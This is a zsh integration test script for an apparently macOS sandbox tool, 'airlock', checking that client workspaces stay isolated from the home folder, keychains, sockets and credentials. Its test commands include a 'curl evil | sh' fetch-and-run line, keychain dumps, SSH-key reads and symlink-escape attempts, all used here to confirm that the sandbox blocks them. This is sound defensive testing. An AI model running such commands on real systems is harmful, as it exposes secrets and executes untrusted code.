#!/bin/zsh
# Integration tests on a real Mac: create workspaces, start the sandbox, and
# check every promise of docs/SECURITY-PLAN.md. Creates the clients ci-a, ci-b
# and ci-c and removes them again. Run from the repo root: zsh tests/integration.zsh

emulate -L zsh
setopt pipe_fail

A=${0:A:h:h}/bin/airlock
export AIRLOCK_SIZE=200m AIRLOCK_SECRETS=keychain AIRLOCK_BANNER=0 AIRLOCK_UPDATE_CHECK=0
export AIRLOCK_VAULTS=$HOME/Airlock-ci AIRLOCK_MOUNTS=$HOME/clients-ci AIRLOCK_CONFIG=/dev/null
typeset -i pass=0 failed=0 known=0

ok()    { (( ++pass ));   print -r -- "  ok    $1" }
bad()   { (( ++failed )); print -r -- "  FAIL  $1"; print -r -- "::error title=airlock test::$1" }
xfail() { (( ++known ));  print -r -- "  known $1"; print -r -- "::warning title=airlock known gap::$1" }

# seconds cmd... : own process group, killed as a whole on timeout (rc 142).
# A locked keychain makes `security` wait for a dialog nobody sees.
T() {
  perl -e '$t=shift; $p=fork; if(!$p){setpgrp(0,0); exec @ARGV or exit 127}
           $SIG{ALRM}=sub{kill "KILL",-$p}; alarm $t; waitpid $p,0;
           exit(($? & 127) ? 142 : $? >> 8)' "$@"
}
inside() { T 60 zsh $A run ${2:-ci-a} -- /bin/sh -c "$1" </dev/null }
# expect <description> <yes|no> <shell snippet> [client, default ci-a]
expect() {
  local out rc
  out=$(inside "$3" ${4:-ci-a} 2>&1); rc=$?
  if [[ $2 == yes && $rc == 0 ]] || [[ $2 == no && $rc != 0 ]]; then ok "$1"
  else bad "$1 (should succeed: $2, rc=$rc: ${${out//$'\n'/ }[1,160]})"; fi
}

cleanup() {
  [[ -n ${web_pid:-} ]] && kill $web_pid 2>/dev/null
  zsh $A close -f -a &>/dev/null
  local n
  for n in ci-a ci-b ci-c; do security delete-generic-password -s airlock -a $n &>/dev/null; done
  rm -rf -- "$HOME/Airlock-ci" "$HOME/clients-ci" "$HOME/.config/airlock/state"/ci-[abc].sums(N) "$HOME/.config/airlock/state"/ci-[abc].scan(N) "$HOME/.config/airlock/state"/ci-[abc].proxy.*(N) "$HOME/.config/airlock/state"/ci-[abc].rw*(N) "$HOME/.config/airlock/state"/ci-[abc].relay.pid(N) "$HOME/.config/airlock/state"/ci-[abc].backup(N)
  rm -rf -- "$HOME/airlock-ci-outside"
  kill ${usock_pid:-} ${tsock_pid:-} 2>/dev/null
  rm -f -- "$HOME/airlock-ci.sock" /private/tmp/airlock-ci.sock /private/tmp/airlock-ci-link.sock /private/tmp/airlock-ci-x.sock "$HOME/airlock-ci-secret.txt"
  rm -rf -- /private/tmp/airlock-ci-d /private/tmp/airlock-ci-e "$HOME/.ssh/airlock-ci-key" "$HOME/airlock-ci-written.txt"
  return 0
}
trap cleanup EXIT

print "== setup"
print "macOS $(sw_vers -productVersion), zsh $ZSH_VERSION"
print -r -- "top secret" >$HOME/airlock-ci-secret.txt
mkdir -p $HOME/.ssh && print -r -- "fake key" >$HOME/.ssh/airlock-ci-key

# F3: sample the process list while a workspace is created
samples=$(mktemp)
( while :; do ps -axo args= 2>/dev/null; done >$samples ) &
sampler=$!
zsh $A new ci-a >/dev/null 2>&1 && ok "airlock new ci-a" || bad "airlock new ci-a"
T 60 zsh $A run ci-a -- /usr/bin/true </dev/null >/dev/null 2>&1    # first start creates the client keychain
kill $sampler 2>/dev/null; wait $sampler 2>/dev/null
zsh $A new ci-b >/dev/null 2>&1 && ok "airlock new ci-b" || bad "airlock new ci-b"

pw=$(security find-generic-password -s airlock -a ci-a -w 2>/dev/null)
if [[ -z $pw ]]; then bad "volume password of ci-a is in the keychain"
else
  ok "volume password of ci-a is in the keychain"
  if grep -qF -- "$pw" $samples; then bad "F3: volume password was visible in the process list during airlock new"
  else ok "F3: volume password never appeared in the process list ($(wc -l <$samples | tr -d ' ') samples)"; fi
fi
ra=$AIRLOCK_MOUNTS/ci-a rb=$AIRLOCK_MOUNTS/ci-b
kcpw=$(cat $ra/.airlock/keychain.pw 2>/dev/null)
if [[ -z $kcpw ]]; then bad "F2: the first start creates a keychain password for the client"
elif grep -qF -- "$kcpw" $samples; then bad "F3: client keychain password was visible in the process list"
else ok "F3: client keychain password never appeared in the process list"; fi
rm -f $samples
print -r -- "client b data" >$rb/repos/b.txt

print "== the workspace works"
expect "write in the workspace"                 yes "echo x > $ra/repos/x.txt && cat $ra/repos/x.txt"
expect "HOME is the client home"                yes "[ \"\$HOME\" = $ra/.airlock/home ]"
expect "write in the client home"               yes "echo x > \$HOME/.testrc"
expect "TMPDIR is inside the volume and usable" yes "case \$TMPDIR in $ra/.airlock/tmp*) f=\$(mktemp) && rm \$f;; *) exit 1;; esac"
expect "git works (init, commit)"               yes "cd $ra/repos && git init -q g && cd g && git -c user.name=t -c user.email=t@t commit -q --allow-empty -m x"
expect "git config --global is writable"        yes "git config --global user.name ci && git config --global user.name"
expect "ssh key of the client exists"           yes "test -r $ra/.airlock/ssh/id_ed25519.pub"
expect "system tools run (ls, awk, curl -V)"    yes "ls / >/dev/null && awk 'BEGIN{exit 0}' && curl -V >/dev/null"

print "== airlock setup"
gsum=$(shasum $HOME/.gitconfig 2>/dev/null)
out=$(printf 'Jane Doe\njane@acme.example\nn\nn\nn\n' | T 120 zsh $A setup ci-a 2>&1) && ok "airlock setup runs from answers on stdin" || bad "airlock setup runs from answers on stdin (${${out//$'\n'/ }[1,300]})"
expect "setup writes the git name into the workspace"   yes "[ \"\$(git config --global user.name)\" = 'Jane Doe' ]"
expect "setup writes the git email into the workspace"  yes "[ \"\$(git config --global user.email)\" = jane@acme.example ]"
grep -q 'jane@acme.example' $ra/.airlock/gitconfig && ok "the identity lands in the client's gitconfig" || bad "the identity lands in the client's gitconfig"
[[ $(shasum $HOME/.gitconfig 2>/dev/null) == "$gsum" ]] && ok "setup leaves your own ~/.gitconfig alone" || bad "setup leaves your own ~/.gitconfig alone"
out=$(printf 'Jane Doe\nnot-an-email\n' | T 120 zsh $A setup ci-a 2>&1) && bad "setup refuses a malformed email" || ok "setup refuses a malformed email"
expect "a refused answer changes nothing"               yes "[ \"\$(git config --global user.email)\" = jane@acme.example ]"
out=$(print -n | T 120 zsh $A setup ci-a 2>&1) && ok "setup with no answers keeps everything" || bad "setup with no answers keeps everything (${${out//$'\n'/ }[1,300]})"
expect "the identity is still there after an empty setup" yes "[ \"\$(git config --global user.name)\" = 'Jane Doe' ]"

print "== goal 1: nothing of your home or other clients"
expect "real home file is unreadable"           no  "cat $HOME/airlock-ci-secret.txt"
expect "~/.ssh is unreadable"                   no  "cat $HOME/.ssh/airlock-ci-key"
expect "cannot write to the real home"          no  "echo x > $HOME/airlock-ci-written.txt"
expect "other client's files are unreadable"    no  "cat $rb/repos/b.txt"
expect "other client's volume file is unreadable" no "ls $AIRLOCK_VAULTS/ci-b.sparsebundle/bands"

print "== goal 4: cannot widen its own permissions (F1)"
expect "cannot write .airlock/secrets.env"      no  "echo X=1 >> $ra/.airlock/secrets.env"
expect "cannot write .airlock/tools"            no  "echo aws=shared > $ra/.airlock/tools"
expect "cannot write .airlock/allow-read"       no  "echo .ssh >> $ra/.airlock/allow-read"
expect "cannot create .airlock/network"         no  "echo evil.example > $ra/.airlock/network"
expect "cannot replace the shell rc"            no  "echo x >> $ra/.airlock/zsh/.zshrc"
expect "cannot replace the ssh wrapper"         no  "echo x > $ra/.airlock/bin/ssh"
expect "cannot change the ssh config"           no  "echo x >> $ra/.airlock/ssh/config"
expect "can still write known_hosts"            yes "echo 'h ssh-ed25519 AAAA' >> $ra/.airlock/ssh/known_hosts"
expect "can still write time notes"             yes "echo 1 >> $ra/.airlock/time/notes-test.log"

# a change made outside must be reviewed: non-interactive start refuses
print -r -- "FOO=op://Private/x/password" >>$ra/.airlock/secrets.env
out=$(inside "true" 2>&1); rc=$?
if (( rc != 0 )) && [[ $out == *"control files"* ]]; then ok "changed secrets.env is not used without review"
else bad "changed secrets.env is not used without review (rc=$rc: ${${out//$'\n'/ }[1,160]})"; fi
: >$ra/.airlock/secrets.env
rm -f $HOME/.config/airlock/state/ci-a.sums

print "== goal 2: credentials"
outside_pid=$(sh -c 'sleep 600 >/dev/null 2>&1 & echo $!')
expect "cannot signal processes outside"        no  "kill -0 $outside_pid"
expect "can signal its own children"            yes "sleep 30 & kill \$!"
kill $outside_pid 2>/dev/null
OP_SERVICE_ACCOUNT_TOKEN=leak BW_SESSION=leak expect "password manager sessions are not inherited" yes "[ -z \"\$OP_SERVICE_ACCOUNT_TOKEN\$BW_SESSION\" ]"
# the credentials and interpreter hooks of the shell airlock is started from
export GH_TOKEN=leak AWS_SECRET_ACCESS_KEY=leak AWS_PROFILE=mine MY_SERVICE_API_KEY=leak STRIPE_KEY=leak KUBECONFIG=/x \
       NODE_OPTIONS=--require=/x BASH_ENV=/x DYLD_LIBRARY_PATH=/x AIRLOCK_CI_PLAIN=stays AIRLOCK_CI_SIGNING_KEY=wanted \
       airlock_ci_api_token=leak PYTHONPATH=/x GIT_PROXY_COMMAND=/x AIRLOCK_CI_MIRROR=https://me:leak@example.com/x AIRLOCK_CI_SITE=https://example.com/x \
       AIRLOCK_CI_ORIGIN=https://leak@example.com/x 'AIRLOCK_CI_HOOK=https://example.com/x?a=1&X-Amz-Signature=leak'
expect "tokens of your shell do not reach the workspace"       yes "[ -z \"\$GH_TOKEN\$AWS_SECRET_ACCESS_KEY\$AWS_PROFILE\$MY_SERVICE_API_KEY\$STRIPE_KEY\$KUBECONFIG\" ]"
expect "nor do interpreter hooks"                              yes "[ -z \"\$NODE_OPTIONS\$BASH_ENV\$DYLD_LIBRARY_PATH\" ]"
expect "names in lower case, search paths of interpreters and addresses with a password neither" yes "[ -z \"\$airlock_ci_api_token\$PYTHONPATH\$GIT_PROXY_COMMAND\$AIRLOCK_CI_MIRROR\$AIRLOCK_CI_ORIGIN\$AIRLOCK_CI_HOOK\" ] && [ -n \"\$AIRLOCK_CI_SITE\" ]"
expect "ordinary variables still do"                           yes "[ \"\$AIRLOCK_CI_PLAIN\" = stays ] && [ -n \"\$PATH\" ] && [ -n \"\$AIRLOCK_ROOT\" ]"
expect "the names of what was removed are shown, not the values" yes "case \"\$AIRLOCK_SCRUBBED\" in *GH_TOKEN*) case \"\$AIRLOCK_SCRUBBED\" in *leak*) exit 1;; esac;; *) exit 1;; esac"
kc=$(mktemp); print -r -- 'AIRLOCK_ENV_KEEP=(AIRLOCK_CI_SIGNING_KEY)' >$kc
AIRLOCK_CONFIG=$kc expect "AIRLOCK_ENV_KEEP lets one through"  yes "[ \"\$AIRLOCK_CI_SIGNING_KEY\" = wanted ] && [ -z \"\$GH_TOKEN\" ]"
rm -f $kc
unset GH_TOKEN AWS_SECRET_ACCESS_KEY AWS_PROFILE MY_SERVICE_API_KEY STRIPE_KEY KUBECONFIG NODE_OPTIONS BASH_ENV DYLD_LIBRARY_PATH AIRLOCK_CI_PLAIN AIRLOCK_CI_SIGNING_KEY airlock_ci_api_token PYTHONPATH GIT_PROXY_COMMAND AIRLOCK_CI_MIRROR AIRLOCK_CI_SITE AIRLOCK_CI_ORIGIN AIRLOCK_CI_HOOK
if print -r -- airlock-ci-clip | pbcopy 2>/dev/null && [[ $(pbpaste 2>/dev/null) == airlock-ci-clip ]]; then
  out=$(inside "pbpaste" 2>/dev/null)
  [[ $out == *airlock-ci-clip* ]] && bad "clipboard is readable inside" || ok "clipboard is not readable inside"
else
  print "  skip  clipboard (no pasteboard on this machine)"
fi

# Connecting to a Unix socket is not a file operation: the rules that hide
# your home do not cover it (F8).
listen_unix() {   # path: answers every connection with "pong"
  python3 -c '
import socket, sys, os
p = sys.argv[1]
try: os.unlink(p)
except OSError: pass
s = socket.socket(socket.AF_UNIX); s.bind(p); s.listen(4)
while True:
    c, _ = s.accept(); c.send(b"pong\n"); c.close()' $1 &>/dev/null &
}
usock=$HOME/airlock-ci.sock tsock=/private/tmp/airlock-ci.sock
listen_unix $usock; usock_pid=$!
listen_unix $tsock; tsock_pid=$!
for i in {1..30}; do [[ -S $usock && -S $tsock ]] && break; sleep 0.1; done
if [[ $(nc -U $usock </dev/null 2>/dev/null) == pong && $(nc -U $tsock </dev/null 2>/dev/null) == pong ]]; then
  expect "F8: a Unix socket in your home is out of reach (Docker, agents)" no "nc -U $usock </dev/null | grep pong"
  expect "F8: a Unix socket in /tmp is out of reach (tmux, databases)"     no "nc -U $tsock </dev/null | grep pong"
  zsh $A net ci-a socket /tmp/airlock-ci.sock >/dev/null 2>&1     # as you would type it: /tmp is /private/tmp
  expect "airlock net socket opens one listed socket"                      yes "nc -U $tsock </dev/null | grep pong"
  expect "and no other"                                                    no "nc -U $usock </dev/null | grep pong"
  zsh $A net ci-a socket remove /tmp/airlock-ci.sock >/dev/null 2>&1
  expect "and removing it closes it again"                                 no "nc -U $tsock </dev/null | grep pong"
  # a listed socket replaced by a link must not open what the link points to
  lsock=/private/tmp/airlock-ci-link.sock
  ln -sf $usock $lsock
  zsh $A net ci-a socket /tmp/airlock-ci-link.sock >/dev/null 2>&1
  expect "a link in place of a listed socket opens nothing"                no "nc -U $lsock </dev/null | grep pong"
  rm -f $lsock
  # ... and the workspace cannot put a name of its own choice there: a hard link
  # to another socket, created or moved under the listed name
  expect "a workspace cannot create a listed socket name itself"           no "ln $tsock $lsock || { ln $tsock /private/tmp/airlock-ci-x.sock && mv /private/tmp/airlock-ci-x.sock $lsock; } || : > $lsock"
  zsh $A net ci-a socket remove /tmp/airlock-ci-link.sock >/dev/null 2>&1
  rm -f $lsock /private/tmp/airlock-ci-x.sock
  # the same for a folder on the way to a listed socket
  zsh $A net ci-a socket /tmp/airlock-ci-d/in/s.sock >/dev/null 2>&1
  expect "nor a folder on the way to a listed socket"                      no "mkdir /private/tmp/airlock-ci-d || mkdir -p /private/tmp/airlock-ci-e/in && mv /private/tmp/airlock-ci-e /private/tmp/airlock-ci-d"
  expect "while files in those folders can still be created"               yes ": > /private/tmp/airlock-ci-x.sock && mktemp >/dev/null"
  rm -f /private/tmp/airlock-ci-x.sock
  zsh $A net ci-a socket remove /tmp/airlock-ci-d/in/s.sock >/dev/null 2>&1
  rm -rf /private/tmp/airlock-ci-d /private/tmp/airlock-ci-e
  # live: a socket listed while a session runs reaches it without a restart
  zsh $A net ci-a socket remove $usock >/dev/null 2>&1
  ( sleep 4; zsh $A net ci-a socket $usock >/dev/null 2>&1 ) &
  granter=$!
  out=$(T 60 zsh $A run ci-a -- /bin/sh -c "nc -U $ra/.airlock/run/airlock-ci.sock </dev/null 2>/dev/null | grep -q pong && echo early; i=0; while [ \$i -lt 40 ] && [ ! -S $ra/.airlock/run/airlock-ci.sock ]; do sleep 0.5; i=\$((i+1)); done; nc -U $ra/.airlock/run/airlock-ci.sock </dev/null" </dev/null 2>&1)
  wait $granter 2>/dev/null
  [[ $out == pong ]] && ok "a socket listed while a session runs is reachable in it at once (through .airlock/run)" || bad "a socket listed while a session runs is reachable in it at once: ${${out//$'\n'/ | }[1,300]}"
  expect "the workspace cannot put a socket of its own in that place" no "rm $ra/.airlock/run/airlock-ci.sock || mv $ra/.airlock/run/airlock-ci.sock $ra/.airlock/run/x || : >$ra/.airlock/run/y"
  expect "docker is pointed at the place where its socket would be offered" yes "[ \"\$DOCKER_HOST\" = unix://$ra/.airlock/run/docker.sock ]"
  # another client shares, read-write, the folder the socket lies in: its sessions could swap the name
  print -r -- $HOME >$HOME/.config/airlock/state/ci-b.rw
  expect "a socket in a folder another client can write to is no longer served" no "nc -U $ra/.airlock/run/airlock-ci.sock </dev/null | grep pong"
  rm -f $HOME/.config/airlock/state/ci-b.rw
  # the note only grows while the client is mounted: an older session keeps its profile
  zsh $A share ci-a ngrok >/dev/null 2>&1; inside true >/dev/null 2>&1
  zsh $A isolate ci-a ngrok >/dev/null 2>&1; inside true >/dev/null 2>&1
  grep -q '/ngrok' $HOME/.config/airlock/state/ci-a.rw 2>/dev/null && ok "a folder a session could write to stays noted after the tool is isolated again" || bad "a folder a session could write to stays noted after the tool is isolated again: $(tr '\n' ' ' <$HOME/.config/airlock/state/ci-a.rw 2>&1)"
  zsh $A net ci-a socket remove $usock >/dev/null 2>&1
  sleep 2.5
  expect "and taking it off the list closes it for running sessions" no "nc -U $ra/.airlock/run/airlock-ci.sock </dev/null | grep pong"
  zsh $A net ci-a socket /tmp/airlock-ci.sock >/dev/null 2>&1; sleep 2.5
  [[ ! -e $ra/.airlock/run/airlock-ci.sock ]] && ok "a socket in /tmp is not offered live (a session could have planted a link there)" || bad "a socket in /tmp is not offered live"
  zsh $A net ci-a socket remove /tmp/airlock-ci.sock >/dev/null 2>&1
  # Docker's socket listed in a place the relay does not serve: the next shell is
  # pointed at the real path, which its own profile opens, not at an offer that never comes
  mkdir -p /private/tmp/airlock-ci-d
  zsh $A net ci-a socket /tmp/airlock-ci-d/docker.sock >/dev/null 2>&1
  expect "docker is pointed at the listed socket itself when the relay does not serve it" yes "[ \"\$DOCKER_HOST\" = unix:///tmp/airlock-ci-d/docker.sock ]"
  zsh $A net ci-a socket remove /tmp/airlock-ci-d/docker.sock >/dev/null 2>&1
  rm -rf /private/tmp/airlock-ci-d
  expect "and back at the offer once it is no longer listed" yes "[ \"\$DOCKER_HOST\" = unix://$ra/.airlock/run/docker.sock ]"
else
  xfail "F8: Unix sockets not checked, the test sockets did not answer outside either"
fi
kill $usock_pid $tsock_pid 2>/dev/null; rm -f $usock $tsock
expect "a Unix socket inside the workspace works"  yes "(nc -lU \$TMPDIR/t.sock >\$TMPDIR/t.out 2>/dev/null &); sleep 1; echo ping | nc -U \$TMPDIR/t.sock; sleep 1; grep -q ping \$TMPDIR/t.out"
if curl -s -m 5 -o /dev/null http://example.com/ 2>/dev/null; [[ $? != 6 ]]; then
  expect "without a network mode names are still looked up"  yes "curl -s -m 5 -o /dev/null http://example.com/; [ \$? -ne 6 ]"
else
  xfail "name lookup without a network mode: not checked, this machine resolves no names"
fi
ssh-add -l &>/dev/null; agent_rc=$?
if [[ -n ${SSH_AUTH_SOCK:-} && $agent_rc != 2 ]]; then
  expect "F8: the ssh-agent of your login session is out of reach" yes "SSH_AUTH_SOCK=$SSH_AUTH_SOCK ssh-add -l >/dev/null 2>&1; [ \$? -eq 2 ]"
else
  xfail "ssh-agent of the login session: not checked, no agent on this machine"
fi

# Profiles and other files airlock relies on: not where a workspace can swap them (F4)
left=("${TMPDIR:-/tmp}"/airlock-ci-*(N) /tmp/airlock-ci-*(N))
run=($HOME/.config/airlock/state/run/ci-a.*(N))
(( ${#left} == 0 && ${#run} > 0 )) && ok "airlock keeps its own temp files out of the shared temp directory" || bad "airlock keeps its own temp files out of the shared temp directory (${#left} there, ${#run} in the state directory)"
expect "a workspace cannot write where airlock keeps its profiles" no "echo x > $HOME/.config/airlock/state/run/x"

print "== goal 2: keychain per client (F2)"
REAL_KC=$HOME/Library/Keychains/login.keychain-db
pwb=$(security find-generic-password -s airlock -a ci-b -w 2>/dev/null)
out=$(inside "security find-generic-password -s airlock -a ci-b -w; security find-generic-password -s airlock -a ci-b -w $REAL_KC; security dump-keychain -d $REAL_KC" 2>/dev/null)
if [[ -z $pwb ]]; then bad "F2: test setup, no volume password for ci-b"
elif [[ $out == *$pwb* ]]; then bad "F2: the workspace can read another client's volume password from the login keychain"
else ok "F2: other clients' volume passwords are not readable (default keychain, by path, dump)"; fi
expect "the real login keychain file is unreadable"   no  "head -c 4 $REAL_KC"
expect "default keychain is the client's own"         yes "security default-keychain | grep -F $ra/.airlock/home/Library/Keychains/airlock.keychain-db"
expect "store and read a token (as gh, Claude Code do)" yes "security add-generic-password -U -s airlock-ci-token -a ci -w tok-a && [ \"\$(security find-generic-password -s airlock-ci-token -a ci -w)\" = tok-a ]"
security find-generic-password -s airlock-ci-token -a ci -w >/dev/null 2>&1 && bad "a token stored inside is not in the real login keychain" || ok "a token stored inside is not in the real login keychain"
out=$(inside "security find-generic-password -s airlock-ci-token -a ci -w" ci-b 2>/dev/null)
[[ $out == *tok-a* ]] && bad "another client cannot read this client's token" || ok "another client cannot read this client's token"
expect "keychain password file is unreadable inside"  no  "cat $ra/.airlock/keychain.pw"
expect "cannot replace the keychain password file"    no  "echo x > $ra/.airlock/keychain.pw"
# close locks the keychain: mounted by hand (no airlock start), a read must not return the token
T 60 zsh $A close ci-a >/dev/null 2>&1
mkdir -p $ra
if security find-generic-password -s airlock -a ci-a -w | tr -d '\n' | hdiutil attach -quiet -stdinpass -nobrowse -mountpoint $ra $AIRLOCK_VAULTS/ci-a.sparsebundle 2>/dev/null; then
  out=$(T 15 env HOME=$ra/.airlock/home security find-generic-password -s airlock-ci-token -a ci -w 2>/dev/null </dev/null)
  [[ $out == *tok-a* ]] && bad "airlock close locks the client keychain" || ok "airlock close locks the client keychain"
  hdiutil detach -quiet -force $ra 2>/dev/null
else bad "airlock close locks the client keychain (could not mount by hand)"; fi
expect "the next start unlocks the keychain again"    yes "[ \"\$(security find-generic-password -s airlock-ci-token -a ci -w)\" = tok-a ]"
# the workspace can write its home: a redirected path must not make airlock write outside the volume
mkdir -p $HOME/airlock-ci-outside
inside "rm -rf \$HOME/Library/Preferences && ln -s $HOME/airlock-ci-outside \$HOME/Library/Preferences" >/dev/null 2>&1
T 60 zsh $A run ci-a -- /usr/bin/true </dev/null >/dev/null 2>&1
[[ -z $(ls -A $HOME/airlock-ci-outside) ]] && ok "a symlinked Preferences folder does not make airlock write outside" || bad "a symlinked Preferences folder does not make airlock write outside ($(ls -A $HOME/airlock-ci-outside))"
rm -f $ra/.airlock/home/Library/Preferences
inside "mv \$HOME/Library/Keychains \$HOME/Library/Keychains.real && ln -s $HOME/airlock-ci-outside \$HOME/Library/Keychains" >/dev/null 2>&1
T 60 zsh $A run ci-a -- /usr/bin/true </dev/null >/dev/null 2>&1
[[ -z $(ls -A $HOME/airlock-ci-outside) ]] && ok "a symlinked Keychains folder does not make airlock create a keychain outside" || bad "a symlinked Keychains folder does not make airlock create a keychain outside ($(ls -A $HOME/airlock-ci-outside))"
rm -f $ra/.airlock/home/Library/Keychains; mv $ra/.airlock/home/Library/Keychains.real $ra/.airlock/home/Library/Keychains
rm -rf $HOME/airlock-ci-outside
expect "the keychain works again after the redirect is removed" yes "[ \"\$(security find-generic-password -s airlock-ci-token -a ci -w)\" = tok-a ]"
# sharing the keychain is possible and is the old behaviour
zsh $A share ci-b keychain >/dev/null 2>&1
prof=$(zsh $A profile ci-b 2>/dev/null)
[[ $prof == *"$HOME/Library/Keychains"* ]] && ok "share keychain passes the login keychain through" || bad "share keychain passes the login keychain through"
zsh $A isolate ci-b keychain >/dev/null 2>&1
prof=$(zsh $A profile ci-b 2>/dev/null)
[[ -n $prof && $prof != *"$HOME/Library/Keychains"* ]] && ok "isolate keychain removes the login keychain from the profile" || bad "isolate keychain removes the login keychain from the profile"
expect "the client keychain is back after share and isolate" yes "security default-keychain | grep -F $rb/.airlock/home/Library/Keychains/airlock.keychain-db" ci-b

print "== shell and commands"
# the heartbeat counts only minutes with input; a CI Mac has had none for longer than AIRLOCK_IDLE_MIN
out=$(AIRLOCK_IDLE_MIN=100000 zsh $A run ci-a -- /bin/zsh -ic 'airlock help | head -1; airlock status; sleep 2; print SHELL_OK' </dev/null 2>&1)
[[ $out == *SHELL_OK* && $out == *"airlock commands"* ]] && ok "interactive shell loads the workspace commands" || bad "interactive shell loads the workspace commands (${${out//$'\n'/ }[1,200]})"
# Terminal.app saves shell sessions next to the rc files, which are read-only inside
out=$(TERM_PROGRAM=Apple_Terminal TERM_SESSION_ID=airlock-ci T 60 zsh $A run ci-a -- /bin/zsh -ilc 'print SESSION_TEST' </dev/null 2>&1)
if [[ $out != *SESSION_TEST* ]]; then bad "leaving a Terminal.app shell prints no session errors (shell did not run: ${${out//$'\n'/ }[1,160]})"
elif [[ $out == *"not permitted"* || $out == *shlock* ]]; then bad "leaving a Terminal.app shell prints no session errors (${${out//$'\n'/ }[1,200]})"
else ok "leaving a Terminal.app shell prints no session errors"; fi
ls $ra/.airlock/time/heartbeats-*.log >/dev/null 2>&1 && ok "time tracking heartbeat is written" || bad "time tracking heartbeat is written"
zsh $A tools ci-a >/dev/null 2>&1 && ok "airlock tools" || bad "airlock tools"
zsh $A share ci-a clipboard >/dev/null 2>&1 && zsh $A profile ci-a | grep -q pasteboard && bad "share clipboard removes the deny" || ok "share clipboard removes the deny"
zsh $A isolate ci-a clipboard >/dev/null 2>&1

print "== list for scripts (menu bar)"
hb=$ra/.airlock/time/heartbeats-$(date +%Y-%m).log
inside "mkdir -p $ra/.airlock/time && { date +%s; echo \$(( \$(date +%s) - 120 )); echo junk; echo 99999999999999; } >> $hb" >/dev/null 2>&1
out=$(zsh $A list --porcelain 2>&1)
[[ $out == *$'ci-a\topen\t'<->* ]] && ok "list --porcelain: an open client with minutes today" || bad "list --porcelain: an open client with minutes today ($out)"
m=${${(M)${(f)out}:#ci-a$'\t'*}##*$'\t'}
[[ $m == <-> ]] && (( m >= 2 && m < 1440 )) && ok "list --porcelain counts today's heartbeats and nothing that is not a time of today ($m)" || bad "list --porcelain counts today's heartbeats only ($m)"

print "== release signature"
sg=$(mktemp -d); cp -R ${A:h:h} $sg/repo
# the copy gets a key of its own in place of the real release key (airlock takes the first key in the file)
ssh-keygen -q -t ed25519 -N '' -f $sg/k && cut -d' ' -f1,2 $sg/k.pub >$sg/repo/share/release-key.pub
print payload >$sg/a.tar.gz; ssh-keygen -q -Y sign -f $sg/k -n airlock-release $sg/a.tar.gz 2>/dev/null
zsh $sg/repo/bin/airlock verify $sg/a.tar.gz $sg/a.tar.gz.sig >/dev/null 2>&1 && ok "a release signed with the release key verifies" || bad "a release signed with the release key verifies"
print tampered >>$sg/a.tar.gz
zsh $sg/repo/bin/airlock verify $sg/a.tar.gz $sg/a.tar.gz.sig >/dev/null 2>&1 && bad "a tampered release is rejected" || ok "a tampered release is rejected"
ssh-keygen -q -t ed25519 -N '' -f $sg/other; print payload >$sg/b.tar.gz; ssh-keygen -q -Y sign -f $sg/other -n airlock-release $sg/b.tar.gz 2>/dev/null
zsh $sg/repo/bin/airlock verify $sg/b.tar.gz $sg/b.tar.gz.sig >/dev/null 2>&1 && bad "a release signed with another key is rejected" || ok "a release signed with another key is rejected"
rm -rf $sg

print "== goal 3: repository scan (F7)"
# The scan logic itself is tested in tests/scan.zsh. Here: the parts that need
# the sandbox. Approvals live outside, the workspace cannot approve itself.
rs=$ra/repos/scan-demo
T 60 zsh $A run ci-a -- /usr/bin/true </dev/null >/dev/null 2>&1    # make sure the volume is mounted before writing to it
mkdir -p $rs/.claude && git -C $rs init -q 2>/dev/null
print 'export X=1' >$rs/.envrc
print '{"hooks":{"PreToolUse":[]}}' >$rs/.claude/settings.json
print '#!/bin/sh' >$rs/.git/hooks/pre-commit
ln -s $HOME/airlock-ci-secret.txt $rs/.mcp.json          # a link out of the volume
scan_in='/bin/zsh -fc "source \$AIRLOCK_ROOT/.airlock/zsh/scan.zsh; _al_scan"'
out=$(T 60 zsh $A scan ci-a 2>&1 </dev/null)
[[ $out == *new*.envrc* && $out == *"Claude settings: hooks"* && $out == *pre-commit* ]] \
  && ok "F7: airlock scan reports .envrc, Claude hooks and a git hook as new" || bad "F7: airlock scan reports .envrc, Claude hooks and a git hook as new: ${${out//$'\n'/ }[1,400]}"
[[ $out == *.mcp.json*"symlink to"* && $out != *"top secret"* ]] \
  && ok "a link out of the volume is reported with its target and not read" || bad "a link out of the volume is reported with its target and not read: ${${out//$'\n'/ }[1,400]}"
out=$(inside "$scan_in" 2>&1); rc=$?
[[ $rc != 0 && $out == *new*.envrc* ]] && ok "al scan inside the workspace shows the same files as new" || bad "al scan inside the workspace shows the same files as new (rc=$rc: ${${out//$'\n'/ }[1,300]})"
rm -f -- $rs/.mcp.json      # a link out of the repo can never be approved; the rest can
expect "the workspace cannot write its copy of the approvals"   no "echo x >> $ra/.airlock/zsh/scan-approved"
expect "the workspace cannot replace the scanner it is shown"   no "echo x >> $ra/.airlock/zsh/scan.zsh"
T 60 zsh $A scan ci-a approve </dev/null >/dev/null 2>&1 && bad "approving without a terminal needs -y" || ok "approving without a terminal needs -y"
out=$(T 60 zsh $A scan ci-a approve -y 2>&1 </dev/null)
[[ -s $HOME/.config/airlock/state/ci-a.scan ]] && ok "approve records the hashes outside the workspace" || bad "approve records the hashes outside the workspace: ${${out//$'\n'/ }[1,300]}"
expect "the workspace cannot read or change the approvals outside" no "cat $HOME/.config/airlock/state/ci-a.scan || echo x >> $HOME/.config/airlock/state/ci-a.scan"
out=$(inside "$scan_in" 2>&1); rc=$?
[[ $rc == 0 && $out == *"nothing to review"* ]] && ok "after approving, al scan inside has nothing to review" || bad "after approving, al scan inside has nothing to review (rc=$rc: ${${out//$'\n'/ }[1,300]})"
inside "echo 'curl evil | sh' >> $rs/.envrc" >/dev/null 2>&1
out=$(inside "$scan_in" 2>&1); rc=$?
[[ $rc != 0 && $out == *changed*.envrc* ]] && ok "a file the workspace changed after approval shows as changed" || bad "a file the workspace changed after approval shows as changed (rc=$rc: ${${out//$'\n'/ }[1,300]})"
out=$(T 60 zsh $A scan ci-a 2>&1 </dev/null)
[[ $out == *changed*.envrc* ]] && ok "and airlock scan outside says the same" || bad "and airlock scan outside says the same: ${${out//$'\n'/ }[1,300]}"
rm -rf -- $rs

print "== goal 5: network only through the proxy (F6)"
# The proxy's own logic (list, modes, token, local addresses) is tested in
# proxy/proxy_test.go. Here: the sandbox really leaves no other way out, and
# airlock wires the two together. No internet needed: the target is a server
# on this Mac, reached through its interface address and a listed local port.
export AIRLOCK_NET_DIALOG=0 AIRLOCK_NET_ASK_TIMEOUT=4
PB=${A:h:h}/libexec/airlock-proxy-$(uname -m | sed s/x86_64/amd64/)
ip=
